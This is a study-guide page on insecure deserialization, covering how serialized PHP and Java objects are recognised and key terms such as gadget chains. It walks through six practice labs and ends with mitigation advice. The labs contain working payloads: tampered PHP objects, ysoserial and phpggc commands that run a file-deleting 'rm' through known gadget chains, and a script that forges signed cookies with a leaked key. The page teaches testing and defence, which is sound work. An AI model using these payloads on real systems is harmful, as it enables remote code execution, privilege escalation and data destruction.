[Home](../README.md) / [Web security](README.md) / Files and server

# Insecure deserialization

| Reference | Details |
|---|---|
| **Summary** | Untrusted data is converted into objects, which can change application logic or execute code. |
| **Impact** | Remote code execution or privilege escalation. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-502](https://cwe.mitre.org/data/definitions/502.html) |
| **OWASP Top 10 (2025)** | A08 Software or Data Integrity Failures |
| **Where to test** | Cookies, hidden fields and API bodies with PHP, Java, .NET or Python objects |
| **Tools** | ysoserial, phpggc, Burp Suite |
| **Remediation** | Do not deserialize data that users can modify. |
| **Practice** | 6 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [Identification](#identification) · [Key terms](#key-terms) · [Labs](#labs) · [Mitigation](#mitigation)

## Description

- **Serialization** turns an object into text or bytes, so it can be stored or sent.
- **Deserialization** turns it back into an object.

It becomes insecure when the app does this with data a user can change. The attacker may even send an object of a completely different type.

## Impact

- Remote code execution
- Privilege escalation
- Access to files
- Denial of service

## Identification

### PHP

Letters show the type and numbers show the length:

```php
$user->name = "carlos";
$user->isLoggedIn = true;
```

```text
O:4:"User":2:{s:4:"name";s:6:"carlos";s:10:"isLoggedIn";b:1;}
```

### Java

- Starts with `ac ed` in hexadecimal, or `rO0` in Base64.
- In source code, look for `readObject()`.

## Key terms

- **Magic method:** a method that runs automatically, such as Python's `__init__` or PHP's `__destruct`.
- **Gadget:** existing code in the app that helps an attacker reach a goal.
- **Gadget chain:** several gadgets linked together. The attacker controls only the data. All the code is already there.
- **Sink gadget:** the last step, where the damage happens.

A chain in a popular library, such as Apache Commons Collections, may work on any site that uses it.

## Labs

Select a lab to open its steps.

<details>
<summary><b>Lab 1: Change an object</b></summary>

**Goal:** Become an admin and delete `carlos`.

**Method:** The session cookie is a serialized PHP object with an `admin` attribute.

**Steps**

1. Log in and decode the cookie from URL and Base64.
2. Find `s:5:"admin";b:0;` and change it to `b:1`.
3. Encode it again and use it as your cookie.
4. Open `/admin` and delete `carlos`.

</details>

<details>
<summary><b>Lab 2: Change a data type</b></summary>

**Goal:** Become the administrator.

**Method:** In PHP 7 and earlier, `0 == "Example string"` is true, so an integer zero matches the access token (type juggling).

**Steps**

1. Decode the cookie.
2. Change the username to `administrator` and its length to 13.
3. Replace the access token with the number zero:

```text
s:12:"access_token";i:0;
```

4. Encode it, use it as your cookie, open `/admin` and delete `carlos`.

</details>

<details>
<summary><b>Lab 3: Use an existing feature</b></summary>

**Goal:** Delete `/home/carlos/morale.txt`.

**Method:** Account deletion also deletes the avatar path stored in the cookie, which the user controls.

**Steps**

1. Send the delete-account request to Repeater.
2. In the cookie, change `avatar_link` to `/home/carlos/morale.txt` and its length to 23.
3. Send it. The file disappears together with your account.

</details>

<details>
<summary><b>Lab 4: Inject an object in PHP</b></summary>

**Goal:** Delete `/home/carlos/morale.txt`.

**Method:** A class in the source code deletes a file when its object is destroyed, so the payload supplies such an object.

**Steps**

1. The page source mentions `/libs/CustomTemplate.php`. Add `~` to read a backup copy: `/libs/CustomTemplate.php~`
2. Find `__destruct()`. It deletes the file at `lock_file_path`.
3. Encode this object with Base64 and URL encoding, and use it as your cookie:

```text
O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}
```

4. Send any request. The file is deleted.

</details>

<details>
<summary><b>Lab 5: Java with Apache Commons</b></summary>

**Goal:** Delete `/home/carlos/morale.txt`.

**Method:** A library on the server contains a known gadget chain. **ysoserial** generates the payload.

**Steps**

1. Check the cookie. Java objects start with `aced 0005`:

```bash
echo "DATA_TO_CHECK" | base64 -d | xxd | head
```

2. Create the payload:

```bash
java -jar ysoserial.jar CommonsCollections4 "rm /home/carlos/morale.txt" | base64 -w 0
```

3. URL-encode the result, use it as the cookie and send it.

**Notes**

- To test safely first, use a command such as `ping YOUR-COLLABORATOR`.
- Java 16 and later need extra `--add-opens` options, which the tool's page lists.
- `URLDNS` confirms deserialization with a DNS lookup only.
- `JRMPClient` makes the server open a TCP connection to an IP address.

</details>

<details>
<summary><b>Lab 6: PHP with a ready-made chain</b></summary>

**Goal:** Delete `/home/carlos/morale.txt`.

**Method:** The cookie is signed, but the key is disclosed. **phpggc** generates the payload, which is then signed.

**Steps**

1. Decode the cookie. It contains an object and a signature.
2. An error shows that the site uses Symfony 4.3.6.
3. Find the secret key on the debug page under `/cgi-bin`.
4. Create the object:

```bash
./phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64 -w 0
```

5. Sign it with this script:

```php
<?php
$object = "OBJECT-GENERATED-BY-PHPGGC";
$secretKey = "LEAKED-SECRET-KEY";
$cookie = urlencode('{"token":"' . $object . '","sig_hmac_sha1":"' . hash_hmac('sha1', $object, $secretKey) . '"}');
echo $cookie;
```

6. Use the output as your session cookie and send a request.

</details>

## Mitigation

- Do not deserialize data that users can change.
- If you must, check a signature **before** deserializing.
- Prefer simple formats such as JSON.

---

Previous: [Server-side request forgery (SSRF)](32-ssrf.md) | Next: [Buffer overflow](34-buffer-overflow.md)
